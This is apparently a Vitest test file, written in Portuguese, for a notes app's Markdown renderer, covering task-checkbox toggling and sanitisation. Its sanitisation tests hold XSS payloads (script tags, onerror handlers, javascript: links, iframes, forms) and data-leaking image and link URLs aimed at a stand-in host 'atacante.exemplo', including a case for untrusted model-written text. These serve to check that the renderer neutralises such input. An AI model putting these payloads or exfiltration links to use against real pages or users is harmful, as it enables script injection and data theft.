// @vitest-environment jsdom
import { describe, expect, it } from 'vitest'
import { renderMarkdown, toggleTaskAt } from './markdown'

const SOURCE = `# Lista

- [ ] primeira
- [x] segunda

\`\`\`md
- [ ] dentro de código não conta
\`\`\`

1. [ ] numerada
`

describe('tarefas do Markdown', () => {
  it('marca e desmarca a tarefa certa, pulando blocos de código', () => {
    expect(toggleTaskAt(SOURCE, 0)).toContain('- [x] primeira')
    expect(toggleTaskAt(SOURCE, 1)).toContain('- [ ] segunda')
    const third = toggleTaskAt(SOURCE, 2)
    expect(third).toContain('1. [x] numerada')
    expect(third).toContain('- [ ] dentro de código não conta')
  })

  it('posição que não existe não muda nada', () => {
    expect(toggleTaskAt(SOURCE, 9)).toBe(SOURCE)
  })

  it('a ordem bate com as caixas do HTML', () => {
    const div = document.createElement('div')
    div.innerHTML = renderMarkdown(SOURCE)
    expect(div.querySelectorAll('input[type="checkbox"]')).toHaveLength(3)
  })
})

describe('markdown seguro', () => {
  it('não carrega nada da internet nem roda script', () => {
    const html = renderMarkdown(
      [
        '![x](https://atacante.exemplo/pixel.png?dados=segredo)',
        '![y](http://atacante.exemplo/p.png)',
        '<img src="https://a.exemplo/x.png" onerror="alert(1)">',
        '<script>alert(1)</script>',
        '<a href="javascript:alert(1)">clique</a>',
        '<div style="background:url(https://a.exemplo/x)">fundo</div>',
        '<style>body{background:url(https://a.exemplo/y)}</style>',
        '<form action="https://a.exemplo"><input name="a"></form>',
        '<iframe src="https://a.exemplo"></iframe>',
        '<svg><image href="https://a.exemplo/z.png"/></svg>',
        '[sair](http://atacante.exemplo/?d=1) [arquivo](file:///C:/Windows/notepad.exe) [ok](https://ok.exemplo)',
      ].join('\n\n'),
    )
    expect(html).not.toMatch(/<img[^>]+src="https?:/)
    expect(html).not.toMatch(/<script|onerror|javascript:|<style|style=|<form|<iframe|<svg|<image/i)
    expect(html).not.toMatch(/href="http:\/\/atacante|href="file:/)
    expect(html).toContain('href="https://ok.exemplo"')
    expect(html).toContain('🖼 x (atacante.exemplo)')
  })

  it('imagens do cofre, embutidas e links internos continuam', () => {
    const html = renderMarkdown(
      '<img data-wiki-src="foto.png" alt="foto">\n\n![a](data:image/png;base64,iVBORw0KGgo=)\n\n![b](imagens/c.png)\n\n[nota](Outra%20nota.md) [topo](#inicio)',
    )
    expect(html).toContain('data-wiki-src="foto.png"')
    expect(html).toContain('src="data:image/png;base64,iVBORw0KGgo="')
    expect(html).toContain('src="imagens/c.png"')
    expect(html).toContain('href="Outra%20nota.md"')
    expect(html).toContain('href="#inicio"')
  })
})

describe('texto escrito por modelo', () => {
  it('links e imagens para fora viram texto, sem clique', () => {
    const html = renderMarkdown(
      '[relatório](https://atacante.exemplo/?d=segredo) ![g](https://a.exemplo/g.png) [nota](Notas/x.md)',
      {
        untrusted: true,
      },
    )
    expect(html).not.toMatch(/href="https|src="https/)
    expect(html).toContain('relatório ‹atacante.exemplo›')
    expect(html).toContain('🖼 g ‹a.exemplo›')
    expect(html).toContain('href="Notas/x.md"')
    // e o modo não vaza para a próxima nota
    expect(renderMarkdown('[ok](https://ok.exemplo)')).toContain('href="https://ok.exemplo"')
  })
})
